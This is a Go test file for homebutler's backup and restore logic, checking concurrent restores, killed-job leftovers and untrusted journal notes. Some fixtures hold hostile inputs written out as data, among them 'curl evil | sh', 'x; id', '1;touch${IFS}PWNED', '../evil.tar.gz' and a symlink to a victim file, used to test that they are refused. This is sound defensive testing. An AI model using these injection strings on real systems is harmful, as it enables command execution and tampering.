package backup

import (
	"context"
	"encoding/json"
	"errors"
	"io"
	"os"
	"path/filepath"
	"runtime"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/Higangssh/homebutler/internal/util"
)

// This file is about what a restore meets that is not the app's and not its own:
// other homebutler jobs, what killed ones left, names that only look like
// homebutler's, and a note somebody else wrote.

func quickLooks(t *testing.T) {
	saved := otherJobPause
	otherJobPause = time.Millisecond
	t.Cleanup(func() { otherJobPause = saved })
}

func backupHelper(id string) *fakeContainer {
	return &fakeContainer{id: id, name: "homebutler-backup-77-0000000a-1", mounts: []map[string]any{volumeOf("v")},
		autoRemove: true, labels: map[string]string{helperLabel: "backup"}}
}

// A backup that started beside a restore was taken for an app: the restore
// blamed an alert rule for it, or asked for the helper to be restarted.
func TestABackupBesideARestoreIsNotTakenForAnApp(t *testing.T) {
	for name, c := range map[string]struct {
		during  *string
		goes    bool // it finds the staging and gives up
		err     string
		warning string
	}{
		"before the swap, and stays": {&keepScript, false, "another homebutler backup is using the same data", ""},
		"before the swap, and goes":  {&keepScript, true, "", ""},
		"in the swap, and stays":     {&swapScript, false, "", "delete that archive and back up again"},
		"in the swap, and goes":      {&swapScript, true, "", ""},
	} {
		t.Run(name, func(t *testing.T) {
			quickLooks(t)
			s, d, app := volumeSite(t)
			helper := backupHelper("h1")
			d.containers = append(d.containers, helper)
			d.during(*c.during, func() { d.start(helper) })
			looks := 0
			d.on["ps"] = func(args []string) error {
				if c.goes && helper.status == "running" {
					if looks++; looks == 3 {
						d.containers = slices.DeleteFunc(d.containers, func(f *fakeContainer) bool { return f == helper })
						helper.status = "gone"
					}
				}
				return nil
			}
			result, err := Restore(s.archive, RestoreOptions{AllowBind: []string{s.dir}, NoKeep: true})
			said := ""
			if err != nil {
				said = err.Error()
			} else {
				said = strings.Join(result.Warnings, "\n")
			}
			if strings.Contains(said, "alert rule") || strings.Contains(said, "Restart it") {
				t.Errorf("said %q of a homebutler helper", said)
			}
			if (err != nil) != (c.err != "") || !strings.Contains(said, c.err+c.warning) {
				t.Fatalf("err = %v, said %q", err, said)
			}
			if err == nil && (c.warning == "") != (said == "") {
				t.Errorf("warnings = %q", said)
			}
			if err == nil && len(result.Kept) != 0 {
				t.Errorf("kept %+v although no app was in the way", result.Kept)
			}
			if len(d.called("stop h1")) != 0 || app.status != "running" {
				t.Errorf("stops %v, app %s", d.called("stop"), app.status)
			}
		})
	}
}

// liveRestore gives the name of the staging of a restore that runs, and of one
// that does not although this very process made it and lives on.
func liveRestore(t *testing.T) (live, dead string) {
	pid := strconv.Itoa(os.Getpid())
	t.Cleanup(holdRestore(pid + "-0a0a0a0a"))
	return stagePrefix + pid + "-0a0a0a0a", stagePrefix + pid + "-0b0b0b0b"
}

// A restore asked of `homebutler mcp` that could not clean up locked every other
// homebutler out of the volume until that process ended, and so did a folder the
// app had named after a process number.
func TestARestoreRunsForAsLongAsItsJob(t *testing.T) {
	j := startJob("restore", t.TempDir())
	if !restoreRuns(stagePrefix + j.id) {
		t.Error("a restore of this process is not known")
	}
	j.end()
	if restoreRuns(stagePrefix + j.id) {
		t.Error("runs on after its end")
	}
	if _, err := os.Lstat(restoreLock(j.id)); !os.IsNotExist(err) {
		t.Errorf("its lock file is left: %v", err)
	}

	// kill -9 leaves the file and lets go of the lock.
	killed := strconv.Itoa(os.Getppid()) + "-0c0c0c0c"
	writeFile(t, restoreLock(killed), "")
	t.Cleanup(func() { _ = os.Remove(restoreLock(killed)) })
	for _, id := range []string{killed, "1-0a0a0a0a", "4294967297-0a0a0a0a", "4294967295-0a0a0a0a"} {
		if restoreRuns(stagePrefix + id) {
			t.Errorf("%s was taken for a restore that runs", id)
		}
	}
	gone := "999999999-0c0c0c0c"
	writeFile(t, restoreLock(gone), "")
	sweepTemp()
	if _, err := os.Lstat(restoreLock(gone)); !os.IsNotExist(err) {
		t.Errorf("the lock file of a killed restore is left: %v", err)
	}
}

// The second of two restores of one file could replace what the first had kept
// of the original, and both named it as kept.
func TestTwoRestoresOfOneBindMountDoNotMix(t *testing.T) {
	live, _ := liveRestore(t)
	s := newSite(t, map[string]map[string]string{"data": {"f": "old"}}, "data")
	conf, volumes := s.path("app.yml"), filepath.Join(filepath.Dir(s.archive), "backup_x", "volumes")
	writeFile(t, conf, "old")
	if err := packFile(context.Background(), conf, payloadOf(conf, volumes)); err != nil {
		t.Fatal(err)
	}
	s.pack(t, Manifest{Services: []ServiceInfo{{Name: "s", Mounts: []Mount{
		bind(s.path("data"), "/data"), {Type: typeFile, Name: conf, Source: conf},
	}}}})
	writeFile(t, conf, "new")
	for _, other := range []string{
		".app.yml" + live, ".data" + live, "data/" + live,
		// Of a restore of a folder around it, and of one inside it.
		live, "../.srv" + live, "../" + live, "data/.sub" + live,
	} {
		tree(t, s.path(other), map[string]string{"new": "of the other"})
		_, err := s.restore()
		if err == nil || !strings.Contains(err.Error(), "another homebutler restore is replacing the same data, in "+s.path(other)+"; wait for it to finish; nothing was changed") {
			t.Errorf("beside %s: err = %v", other, err)
		}
		wantContents(t, s.path(other), "new=of the other")
		if err := os.RemoveAll(s.path(other)); err != nil {
			t.Fatal(err)
		}
		wantContents(t, s.dir, "app.yml=new data/f=old")
	}

	// That of a neighbour is none of its business.
	tree(t, s.path(".database"+live), nil)
	if _, err := s.restore(); err != nil {
		t.Error(err)
	}

	// And one it cannot see, in the same second: no name is given out twice.
	base := filepath.Join(t.TempDir(), "f")
	for _, want := range []string{base, base + "-2", base + "-3"} {
		if got, err := unusedName(base, true); err != nil || got != want {
			t.Errorf("got %s, %v; want %s", got, err, want)
		}
	}
}

// A killed restore leaves a volume half replaced, and only the staging says so
// to a backup into another folder.
func TestABackupOfAHalfReplacedMountSaysSo(t *testing.T) {
	const cut, unused = stagePrefix + "812-0a1b2c3d", stagePrefix + "813-0a1b2c3d"
	for name, want := range map[string]bool{cut + "/old/f": true, unused + "/new/f": false, insidePrefix + "20261222-101500/old/f": false} {
		source := tree(t, t.TempDir(), map[string]string{"f": "1", name: "x"})
		saved := execDocker
		execDocker = func(_ context.Context, _ io.Reader, args ...string) (string, error) {
			at := slices.Index(args, copyScript)
			return inDir(t, copyScript, map[string]string{"/source": source, "/backup/": t.TempDir() + "/"}, args[at+2:]...), nil
		}
		mc := &mountCopy{mount: volume("v", "/v")}
		err := copyMount(newJob(context.Background(), "backup", t.TempDir()), mc, t.TempDir())
		execDocker = saved
		if err != nil || mc.half != want {
			t.Errorf("%s: half = %v, %v; want %v", name, mc.half, err, want)
		}
	}

	data := tree(t, t.TempDir(), map[string]string{"f": "1", cut + "/kept": insidePrefix + "20261222-101500"})
	composeDocker(t, nil, composeContainer{project: "p", service: "web", mounts: []Mount{bind(data, "/data")}})
	result, err := Run(t.TempDir(), Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(result.Warnings) != 1 || !strings.Contains(result.Warnings[0], "cut off while it was replacing "+data) {
		t.Errorf("warnings = %q", result.Warnings)
	}
}

// A backup archives a file of such a name, since a restore only makes folders.
// The restore then left it out.
func TestAFileNamedLikeOurFoldersIsRestored(t *testing.T) {
	const kept, staging = insidePrefix + "20250101-000000", stagePrefix + "999999-0123abcd"
	all := func(v string) string { return kept + "=" + v + " " + staging + "=" + v }
	fresh := func() site {
		s := newSite(t, map[string]map[string]string{"data": {kept: "old", staging: "old"}}, "data")
		s.rewrite(t, "data", map[string]string{kept: "new", staging: "new"})
		return s
	}
	s := fresh()
	left := &claimList{}
	payload := payloadOf(s.path("data"), filepath.Join(filepath.Dir(s.archive), "backup_x", "volumes"))
	if _, err := checkPayload(context.Background(), payload, left.leaveOut); err != nil || len(left.leftOut) != 0 {
		t.Errorf("a volume would be restored without %v (%v)", left.leftOut, err)
	}
	check := func(s site) {
		t.Helper()
		result, err := s.restore()
		if err != nil || len(result.Kept) != 1 {
			t.Fatalf("%+v, %v", result, err)
		}
		wantContents(t, result.Kept[0].Path, all("new"))
		if err := os.RemoveAll(result.Kept[0].Path); err != nil {
			t.Fatal(err)
		}
		wantContents(t, s.path("data"), all("old"))
	}
	check(s)
	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		return
	}
	s = fresh()
	if err := os.Chmod(s.dir, 0o555); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(s.dir, 0o755) })
	check(s)
}

// An image or a compose file can set any label. Such a container was waited for
// instead of being stopped.
func TestAnAppWithTheHelperLabelIsAnApp(t *testing.T) {
	s, d, app := volumeSite(t)
	app.labels = map[string]string{helperLabel: "backup"}
	if _, err := s.restore(); err != nil {
		t.Fatal(err)
	}
	if len(d.called("stop c1")) != 1 || app.status != "running" {
		t.Errorf("stops %v, app %s", d.called("stop"), app.status)
	}
}

// Two restores of one volume from two backup folders: the second deleted the
// staging of the first, which then failed with a line from tar.
func TestARestoreLeavesTheStagingOfARunningOneAlone(t *testing.T) {
	live, dead := liveRestore(t)
	stage := func(found string) (*fakeDocker, error) {
		s, d, _ := volumeSite(t)
		d.says = func(args []string) string {
			if ran(args, stageScript) && !slices.Contains(args, found) {
				return found
			}
			return ""
		}
		_, err := s.restore()
		return d, err
	}
	d, err := stage(live)
	if err == nil || !strings.Contains(err.Error(), "another homebutler restore is replacing the same data, in "+live+"; wait for it to finish; nothing was changed") {
		t.Errorf("err = %v", err)
	}
	if d.ranScript(stageScript) != 1 || len(d.called("stop")) != 0 {
		t.Error("went on beside a running restore")
	}
	if d, err = stage(dead); err != nil || d.ranScript(stageScript) != 2 {
		t.Errorf("err = %v after %d tries, want the dead one's folder named and the payload unpacked", err, d.ranScript(stageScript))
	}
}

// It failed with "tar: ./.homebutler-restore-1-0a0a0a0a: No such file or
// directory", and could have archived half of each.
func TestABackupBesideARestoreSaysSo(t *testing.T) {
	live, dead := liveRestore(t)
	copyIt := func(docker func(args []string) (string, error)) (*mountCopy, error) {
		saved := execDocker
		defer func() { execDocker = saved }()
		execDocker = func(_ context.Context, _ io.Reader, args ...string) (string, error) {
			if args[0] != "run" {
				return "", nil
			}
			return docker(args)
		}
		mc := &mountCopy{mount: Mount{Type: "volume", Name: "v"}}
		return mc, copyMount(newJob(context.Background(), "backup", t.TempDir()), mc, t.TempDir())
	}
	for name, docker := range map[string]func([]string) (string, error){
		"when it begins": func([]string) (string, error) { return live + "\nasks", nil },
		"in the middle": func([]string) (string, error) {
			return live, errors.New("exit status 1: tar: ./pg_wal/1: No such file")
		},
		"when it is over": func([]string) (string, error) {
			return "", errors.New("exit status 1: tar: ./" + live + ": No such file or directory")
		},
	} {
		if mc, err := copyIt(docker); !errors.Is(err, errRestoring) || mc.leftOut != "" {
			t.Errorf("%s: err = %v, left out %q", name, err, mc.leftOut)
		}
	}
	mc, err := copyIt(func(args []string) (string, error) {
		if !slices.Contains(args, dead) {
			return dead + "\nasks", nil
		}
		return dead, nil
	})
	if err != nil || !slices.Equal(mc.ours, []string{dead}) {
		t.Errorf("after a restore that ended: %v, left out %v", err, mc.ours)
	}

	folder := tree(t, t.TempDir(), map[string]string{"f": "1", live + "/new/f": "2"})
	mc = &mountCopy{mount: bind(folder, "/data"), running: true}
	if err := copyMount(newJob(context.Background(), "backup", t.TempDir()), mc, t.TempDir()); !errors.Is(err, errRestoring) {
		t.Errorf("a folder: %v", err)
	}
}

// A kill between making the volume for the old data and writing to it left an
// empty volume, which the next restore presented as old data.
func TestAnEmptyKeptVolumeIsNotOldData(t *testing.T) {
	for want, files := range map[string]map[string]string{
		"unfinished":  {},
		"unfinished ": {"f": "1", keptUnfinished: ""},
		"":            {"f": "1"},
	} {
		if got := inDir(t, earlierScript, map[string]string{"/kept": tree(t, t.TempDir(), files)}, keptUnfinished); got != strings.TrimSpace(want) {
			t.Errorf("%v: said %q, want %q", files, got, want)
		}
	}

	live, _ := liveRestore(t)
	s, d, _ := volumeSite(t)
	d.says = func(args []string) string {
		switch {
		case args[0] == "volume" && args[1] == "ls" && strings.Contains(args[len(args)-1], keptLabel):
			return "whole|1-0000000a\ncut|1-0000000b\nbeing-filled|" + strings.TrimPrefix(live, stagePrefix)
		case ran(args, earlierScript) && slices.Contains(args, "cut:/kept:ro"):
			return "unfinished"
		}
		return ""
	}
	result, err := s.restore()
	if err != nil {
		t.Fatal(err)
	}
	var earlier []string
	for _, k := range result.Kept {
		if k.Earlier {
			earlier = append(earlier, k.Volume)
		}
	}
	if !slices.Equal(earlier, []string{"whole"}) || !slices.Equal(d.called("volume rm"), []string{"volume rm cut"}) {
		t.Errorf("earlier = %v, removed %v", earlier, d.called("volume rm"))
	}
}

// A backup of what a killed restore left half replaced became the newest one
// without a word.
func TestABackupOfWhatACutOffRestoreLeftSaysSo(t *testing.T) {
	data := tree(t, t.TempDir(), map[string]string{"f": "1"})
	root := filepath.Dir(composeDocker(t, nil,
		composeContainer{project: "p", service: "web", mounts: []Mount{bind(data, "/data")}},
		composeContainer{project: "p", service: "db", mounts: []Mount{bind(data, "/data")}}))
	// docker has ids of this form, and the stand-in gives short ones.
	id := fullID("a")
	list, err := os.ReadFile(filepath.Join(root, "ps-p--all"))
	if err != nil {
		t.Fatal(err)
	}
	writeFile(t, filepath.Join(root, "ps-p--all"), strings.Replace(string(list), "|c0|", "|"+id+"|", 1))
	if err := os.Rename(filepath.Join(root, "inspect-c0"), filepath.Join(root, "inspect-"+id)); err != nil {
		t.Fatal(err)
	}

	dir := t.TempDir()
	writeJournal(dir, journal{Restores: []journalEntry{
		{Archive: "a.tar.gz", Pid: os.Getpid(), Stopped: []dataUser{{ID: id, Name: "p-web-1"}, {ID: fullID("b"), Name: "elsewhere"}}},
	}})
	result, err := Run(dir, Options{})
	if err != nil {
		t.Fatal(err)
	}
	if len(result.Warnings) != 1 || !strings.Contains(result.Warnings[0], "left p-web-1 stopped") ||
		!strings.Contains(result.Warnings[0], "homebutler restore "+filepath.Join(dir, "a.tar.gz")) {
		t.Errorf("warnings = %q", result.Warnings)
	}
	if result, err = Run(dir, Options{Service: "db"}); err != nil || len(result.Warnings) != 0 {
		t.Errorf("err = %v, warned %q about a service it did not stop", err, result.Warnings)
	}
}

// The names of what an app has at the top of its data are the app's to choose.
func TestAFolderThatOnlyLooksLikeOursIsTheApps(t *testing.T) {
	const notes, plan = stagePrefix + "notes", insidePrefix + "plan"
	site := func(t *testing.T) site {
		s := newSite(t, map[string]map[string]string{"data": {"app.db": "old", notes + "/f": "old", plan + "/f": "old"}}, "data")
		s.rewrite(t, "data", map[string]string{"app.db": "new", notes + "/f": "new", plan + "/f": "new"})
		tree(t, s.dir, map[string]string{".data" + stagePrefix + "notes/f": "beside", "data" + keptInfix + "mine/f": "beside"})
		return s
	}
	all := func(v string) string { return plan + "/f=" + v + " " + notes + "/f=" + v + " app.db=" + v }

	s := site(t)
	s.damage(t, "data")
	if _, err := s.restore(); err == nil || !strings.Contains(err.Error(), "nothing was changed") {
		t.Fatalf("err = %v", err)
	}
	wantContents(t, s.path("data"), all("new"))

	s = site(t)
	result, err := s.restore()
	if err != nil {
		t.Fatal(err)
	}
	wantContents(t, s.path("data"), all("old"))
	if len(result.Kept) != 1 || len(result.Warnings) != 1 {
		t.Fatalf("kept %+v, warned %q; want the one old folder, and only that Docker was not asked", result.Kept, result.Warnings)
	}
	wantContents(t, result.Kept[0].Path, all("new"))
	wantContents(t, s.path(".data"+stagePrefix+"notes"), "f=beside")

	if runtime.GOOS == "windows" || os.Geteuid() == 0 {
		return
	}
	s = site(t)
	if err := os.Chmod(s.dir, 0o555); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(s.dir, 0o755) })
	if result, err = s.restore(); err != nil || len(result.Kept) != 1 {
		t.Fatalf("in place: %v, %+v", err, result)
	}
	wantContents(t, result.Kept[0].Path, all("new"))
	if err := os.RemoveAll(result.Kept[0].Path); err != nil {
		t.Fatal(err)
	}
	wantContents(t, s.path("data"), all("old"))
}

// The app can make a folder of any name in its volume, and the output has a
// command with that name in it.
func TestAFolderInAVolumeCannotWriteTheDeleteCommand(t *testing.T) {
	const old = insidePrefix + "20270101-000000"
	s, d, _ := volumeSite(t)
	d.says = func(args []string) string {
		if ran(args, swapScript) {
			return strings.Join([]string{insidePrefix + "1;touch${IFS}PWNED", insidePrefix + "2 data", old, old + " data", "data"}, "\n")
		}
		return ""
	}
	result, err := s.restore()
	if err != nil {
		t.Fatal(err)
	}
	var commands []string
	for _, k := range result.Kept {
		if k.Target == "v" && k.Earlier {
			commands = append(commands, k.RemoveCommand())
		}
	}
	if want := []string{"docker run --rm -v v:/v alpine rm -rf /v/" + old}; !slices.Equal(commands, want) {
		t.Errorf("commands = %q, want %q", commands, want)
	}
}

// With sudo, a rootless Docker or colima is out of sight.
func TestNoKeepKeepsTheOldDataWhenDockerCannotBeAsked(t *testing.T) {
	s := oneSite(t)
	result, err := Restore(s.archive, RestoreOptions{AllowBind: []string{s.dir}, NoKeep: true})
	if err != nil {
		t.Fatal(err)
	}
	if len(result.Kept) != 1 || !strings.Contains(strings.Join(result.Warnings, "\n"), "kept although --no-keep was given") {
		t.Fatalf("kept = %+v, warnings = %q", result.Kept, result.Warnings)
	}
	wantContents(t, result.Kept[0].Path, oneNew)
}

// The backup folder can be a share that other machines write to.
func TestANoteNoRestoreWroteIsNotUsed(t *testing.T) {
	s := oneSite(t)
	folder := filepath.Dir(s.archive)
	c1 := fullID("1")
	d := useDocker(t, &fakeContainer{id: "c1", name: "app", status: "exited", mounts: []map[string]any{bindOf(s.path("data"), true)}})
	note := func(entry map[string]any) {
		t.Helper()
		data, err := json.Marshal(map[string]any{"restores": []any{entry}})
		if err != nil {
			t.Fatal(err)
		}
		writeFile(t, filepath.Join(folder, journalName), string(data))
	}
	stopped := []map[string]string{{"id": c1, "name": "app"}}
	for name, entry := range map[string]map[string]any{
		"no container":          {"archive": "a.tar.gz", "stopped": []any{}},
		"an option as id":       {"archive": "a.tar.gz", "stopped": []map[string]string{{"id": "--format={{.Id}}", "name": "x"}, {"id": "c1", "name": "x"}, {"id": "", "name": "x"}}},
		"a name with an escape": {"archive": "a.tar.gz", "stopped": []map[string]string{{"id": c1, "name": "app\x1b[2J"}}},
		"another folder":        {"archive": "../evil.tar.gz", "stopped": stopped},
		"a line break":          {"archive": "a.tar.gz\nevil", "stopped": stopped},
		"a relative folder":     {"archive": "a.tar.gz", "allow_bind": []string{"etc"}, "stopped": stopped},
	} {
		note(entry)
		if cut := CutOffRestores(folder); len(cut) != 0 {
			t.Errorf("%s: reported %+v", name, cut)
		}
	}
	// What is left to choose is quoted, and a command is not read at all.
	note(map[string]any{"archive": "a.tar.gz", "command": "curl evil | sh", "service": "x; id", "stopped": stopped})
	want := "homebutler restore " + s.archive + " --service 'x; id'"
	if cut := CutOffRestores(folder); len(cut) != 1 || cut[0].Command != want {
		t.Errorf("reported %+v, want the command %q", cut, want)
	}

	note(map[string]any{"archive": "a.tar.gz", "stopped": []map[string]string{{"id": "c1", "name": "app"}}})
	if _, err := s.restore(); err != nil {
		t.Fatal(err)
	}
	if len(d.called("start")) != 0 {
		t.Error("started a container on the word of a note no restore wrote")
	}
}

func TestANoteThatCannotBeReadIsNamedAndNotInTheWay(t *testing.T) {
	s := oneSite(t)
	path := filepath.Join(filepath.Dir(s.archive), journalName)
	useDocker(t)
	writeFile(t, path, "{")
	result, err := s.restore()
	if err != nil {
		t.Fatal(err)
	}
	if len(result.Warnings) != 1 || !strings.Contains(result.Warnings[0], path) {
		t.Errorf("warnings = %q, want one naming %s", result.Warnings, path)
	}
}

// With sudo, the folder's owner could have a link in the note's place.
func TestTheNoteIsNotWrittenThroughALink(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("links need a privilege")
	}
	dir := t.TempDir()
	victim := filepath.Join(t.TempDir(), "victim")
	writeFile(t, victim, "mine")
	path := filepath.Join(dir, journalName)
	for _, link := range []string{path, path + ".tmp"} {
		if err := os.Symlink(victim, link); err != nil {
			t.Fatal(err)
		}
	}
	writeJournal(dir, journal{Restores: []journalEntry{{Archive: "a.tar.gz", Stopped: []dataUser{{ID: fullID("1"), Name: "app"}}}}})
	if data, _ := os.ReadFile(victim); string(data) != "mine" {
		t.Errorf("the file behind the link is now %q", data)
	}
	if n, err := readJournal(dir); err != nil || len(n.Restores) != 1 {
		t.Errorf("the note is %+v, %v", n, err)
	}
}

func inGroup(info os.FileInfo, gid int) bool {
	have, ok := groupOf(info)
	return ok && have == gid
}

// Without root, a shared folder came back without the bit that shares it.
func TestAFolderKeepsItsSetgidAndStickyBits(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("no modes")
	}
	s := newSite(t, map[string]map[string]string{"data": {"sub/f": "1", "tmp/": ""}}, "data")
	modes := map[string]os.FileMode{
		"data": 0o775 | os.ModeSetgid, "data/sub": 0o770 | os.ModeSetgid, "data/tmp": 0o777 | os.ModeSticky, "data/sub/f": 0o640,
	}
	// Another group than a new file gets, where this user has one.
	group := os.Getgid()
	groups, _ := os.Getgroups()
	for _, g := range groups {
		if probe := filepath.Join(t.TempDir(), "f"); g != group {
			writeFile(t, probe, "")
			if info, err := os.Stat(probe); err == nil && !inGroup(info, g) && os.Lchown(probe, -1, g) == nil {
				group = g
				break
			}
		}
	}
	for name, mode := range modes {
		if err := os.Lchown(s.path(name), -1, group); err != nil {
			t.Fatal(err)
		}
		if err := os.Chmod(s.path(name), mode); err != nil {
			t.Fatal(err)
		}
	}
	payload := payloadOf(s.path("data"), filepath.Join(filepath.Dir(s.archive), "backup_x", "volumes"))
	if err := copyBind(context.Background(), &mountCopy{mount: bind(s.path("data"), "/data")}, payload); err != nil {
		t.Fatal(err)
	}
	s.pack(t, Manifest{Services: []ServiceInfo{{Name: "s", Mounts: []Mount{bind(s.path("data"), "/data")}}}})
	if _, err := s.restore(); err != nil {
		t.Fatal(err)
	}
	for name, want := range modes {
		info, err := os.Stat(s.path(name))
		if err != nil {
			t.Fatal(err)
		}
		if got := info.Mode() &^ os.ModeDir; got != want {
			t.Errorf("%s is %v, want %v", name, got, want)
		}
		if !inGroup(info, group) {
			t.Errorf("%s does not have group %d again", name, group)
		}
	}
}

// Nothing but the file ties this container to the restore.
func TestAContainerWithOnlyTheFileIsStoppedForIt(t *testing.T) {
	s, d, _ := fileSite(t)
	conf := s.path("conf/app.yml")
	d.containers = append(d.containers,
		&fakeContainer{id: "c2", name: "reader", status: "running", mounts: []map[string]any{bindOf(conf, false)}},
		&fakeContainer{id: "c3", name: "other-file", status: "running", mounts: []map[string]any{bindOf(s.path("conf/other"), true)}},
		&fakeContainer{id: "c4", name: "agent", status: "running", mounts: []map[string]any{bindOf(s.path("conf"), false)}})
	result, err := s.restore()
	if err != nil {
		t.Fatal(err)
	}
	slices.Sort(result.Stopped)
	if !slices.Equal(result.Stopped, []string{"app", "reader"}) {
		t.Errorf("stopped %v, want the two that have the file", result.Stopped)
	}
}

// kill -9 on homebutler closes the script's stdin, and nothing else tells it.
func TestACopyEndsWithTheProcessThatAskedForIt(t *testing.T) {
	for name, script := range map[string]string{"backup": copyScript, "restore": keepScript} {
		if !strings.HasPrefix(script, helperWatchdog) {
			t.Errorf("the %s copy goes on without homebutler", name)
		}
	}
}

func TestAFileAndAFolderDoNotShareAPath(t *testing.T) {
	s := newSite(t, map[string]map[string]string{"data": {"f": "old"}}, "data")
	data := s.path("data")
	volumes := filepath.Join(filepath.Dir(s.archive), "backup_x", "volumes")
	conf := s.path("one.yml")
	writeFile(t, conf, "old")
	for _, name := range []string{"as-file.tar.gz", "conf.tar.gz"} {
		if err := packFile(context.Background(), conf, filepath.Join(volumes, name)); err != nil {
			t.Fatal(err)
		}
	}
	restore := func(mounts ...Mount) *RestoreResult {
		t.Helper()
		s.pack(t, Manifest{Services: []ServiceInfo{{Name: "s", Mounts: mounts}}})
		result, err := s.restore()
		if err != nil {
			t.Fatal(err)
		}
		return result
	}
	refused := func(r *RestoreResult, target, why string) {
		t.Helper()
		if r.Status != RestorePartial || len(r.Refused) != 1 || r.Refused[0].Target != target || !strings.Contains(r.Refused[0].Reason, why) {
			t.Errorf("result = %+v, want %s refused because %q", r, target, why)
		}
	}
	refused(restore(bind(data, "/data"), Mount{Type: typeFile, Name: data, Source: data, Payload: "as-file.tar.gz"}),
		data, "both as a file and as a folder")
	wantContents(t, data, "f=old")

	// The file is swapped and what is said to lie inside it is not written.
	insideFile := filepath.Join(conf, "inner")
	r := restore(Mount{Type: typeFile, Name: conf, Source: conf, Payload: "conf.tar.gz"},
		Mount{Type: "bind", Name: insideFile, Source: insideFile, Payload: filepath.Base(payloadOf(data, volumes))})
	refused(r, insideFile, "which is a file in this archive")
	if got, _ := os.ReadFile(conf); string(got) != "old" {
		t.Errorf("%s holds %q", conf, got)
	}
}

// Between unpacking and the swap the containers are stopped, which takes a while.
func TestAFileReplacedMeanwhileIsNotMovedAside(t *testing.T) {
	s, d, app := fileSite(t)
	conf := s.path("conf/app.yml")
	d.on["stop"] = func([]string) error {
		if err := os.Remove(conf); err != nil {
			return err
		}
		return os.Mkdir(conf, 0o755)
	}
	_, err := s.restore()
	if err == nil || !strings.Contains(err.Error(), "app.yml was replaced while the restore ran") || !strings.Contains(err.Error(), "nothing was changed") {
		t.Fatalf("err = %v", err)
	}
	if info, err := os.Stat(conf); err != nil || !info.IsDir() || app.status != "running" {
		t.Errorf("%v, %v; app %s", info, err, app.status)
	}
	wantNothingLeft(t, s.dir)
}

// changeMeanwhile restores a site whose container something else starts as soon
// as the new data is in place, so that the restore has to put the old back, and
// runs do right before that.
func changeMeanwhile(t *testing.T, s site, do func()) error {
	t.Helper()
	app := &fakeContainer{id: fullID("a"), name: "app", status: "running", started: "2026-12-01T00:00:00Z", mounts: []map[string]any{bindOf(s.path("data"), true)}}
	d := useDocker(t, app)
	done := false
	d.on["ps"] = func([]string) error {
		if _, err := os.Lstat(s.path("data/app.db-wal")); done || app.status == "running" || !os.IsNotExist(err) {
			return nil
		}
		done = true
		do()
		app.status, app.started = "running", "2026-12-01T00:00:09Z"
		return nil
	}
	_, err := s.restore()
	if !done {
		t.Fatalf("the data was never in place: %v", err)
	}
	if app.status != "running" {
		t.Error("the app was left stopped")
	}
	return err
}

// The first restore's staging was gone once the new folder was in place. A
// second one from another backup folder then went ahead and said "Restore
// complete", and the first, which had to put things back, moved its data away.
func TestASecondRestoreWaitsForTheFirstToFinish(t *testing.T) {
	s := oneSite(t)
	other := s
	other.archive = filepath.Join(t.TempDir(), "a.tar.gz")
	data, err := os.ReadFile(s.archive)
	if err != nil {
		t.Fatal(err)
	}
	writeFile(t, other.archive, string(data))

	var second error
	err = changeMeanwhile(t, s, func() {
		saved := execDocker
		execDocker = noDocker
		defer func() { execDocker = saved }()
		_, second = other.restore()
	})
	if second == nil || !strings.Contains(second.Error(), "another homebutler restore is replacing the same data") {
		t.Errorf("the second: %v", second)
	}
	if err == nil || !strings.Contains(err.Error(), "nothing was changed") {
		t.Errorf("the first: %v", err)
	}
	wantContents(t, s.dir, "data/"+strings.ReplaceAll(oneNew, " ", " data/"))
	wantNothingLeft(t, s.dir)
}

func TestPuttingBackMovesNothingOfAnybodyElseAway(t *testing.T) {
	t.Run("a folder", func(t *testing.T) {
		s := oneSite(t)
		err := changeMeanwhile(t, s, func() { s.rewrite(t, "data", map[string]string{"f": "of another"}) })
		if err == nil || !strings.Contains(err.Error(), "something else has replaced it since") || !strings.Contains(err.Error(), "its old data is in "+s.path("data")+keptInfix) {
			t.Fatalf("err = %v", err)
		}
		wantContents(t, s.path("data"), "f=of another")
		_, kept, _ := strings.Cut(err.Error(), "its old data is in ")
		wantContents(t, strings.Fields(kept)[0], oneNew)
	})
	t.Run("gone", func(t *testing.T) {
		s := oneSite(t)
		err := changeMeanwhile(t, s, func() { _ = os.RemoveAll(s.path("data")) })
		if err == nil || !strings.Contains(err.Error(), "nothing was changed") {
			t.Errorf("err = %v", err)
		}
		wantContents(t, s.path("data"), oneNew)
	})
	t.Run("a folder that cannot be renamed", func(t *testing.T) {
		if runtime.GOOS == "windows" || os.Geteuid() == 0 {
			t.Skip("needs a folder this user cannot write to")
		}
		s := oneSite(t)
		if err := os.Chmod(s.dir, 0o555); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { _ = os.Chmod(s.dir, 0o755) })
		theirs := insidePrefix + "20300101-000000"
		err := changeMeanwhile(t, s, func() { writeFile(t, s.path("data/"+theirs+"/f"), "x") })
		if err == nil || !strings.Contains(err.Error(), "another restore has replaced it since, and kept what was there in "+s.path("data/"+theirs)) {
			t.Fatalf("err = %v", err)
		}
		if data, _ := os.ReadFile(s.path("data/app.db")); string(data) != "old" {
			t.Errorf("app.db is %q, want it left as it was", data)
		}
	})
}

func TestWhatARunningRestoreKeptIsNoEarlierOnes(t *testing.T) {
	live, dead := liveRestore(t)
	for staging, want := range map[string]int{live: 0, dead: 1} {
		s := oneSite(t)
		tree(t, s.path(".data"+staging), nil)
		tree(t, s.path("data"+keptInfix+"20300101-000000"), map[string]string{"f": "x"})
		b := &bindTarget{path: s.path("data"), asRoot: func(_ string, err error) error { return err }}
		if err := b.prepare(newJob(context.Background(), "restore", t.TempDir())); (err != nil) != (want == 0) {
			t.Errorf("err = %v", err)
		}
		if got := b.kept(); len(got) != want {
			t.Errorf("beside %s it named %+v", staging, got)
		}
	}
}

// A folder its owner has made read-only cannot change parents as it is.
func TestAReadOnlyFolderIsRestoredAndPutBack(t *testing.T) {
	s := newSite(t, map[string]map[string]string{"data": {"app.db": "old"}}, "data")
	repack := func(mode os.FileMode) {
		if err := os.Chmod(s.path("data"), mode); err != nil {
			t.Fatal(err)
		}
	}
	repack(0o555)
	payload := payloadOf(s.path("data"), filepath.Join(filepath.Dir(s.archive), "backup_x", "volumes"))
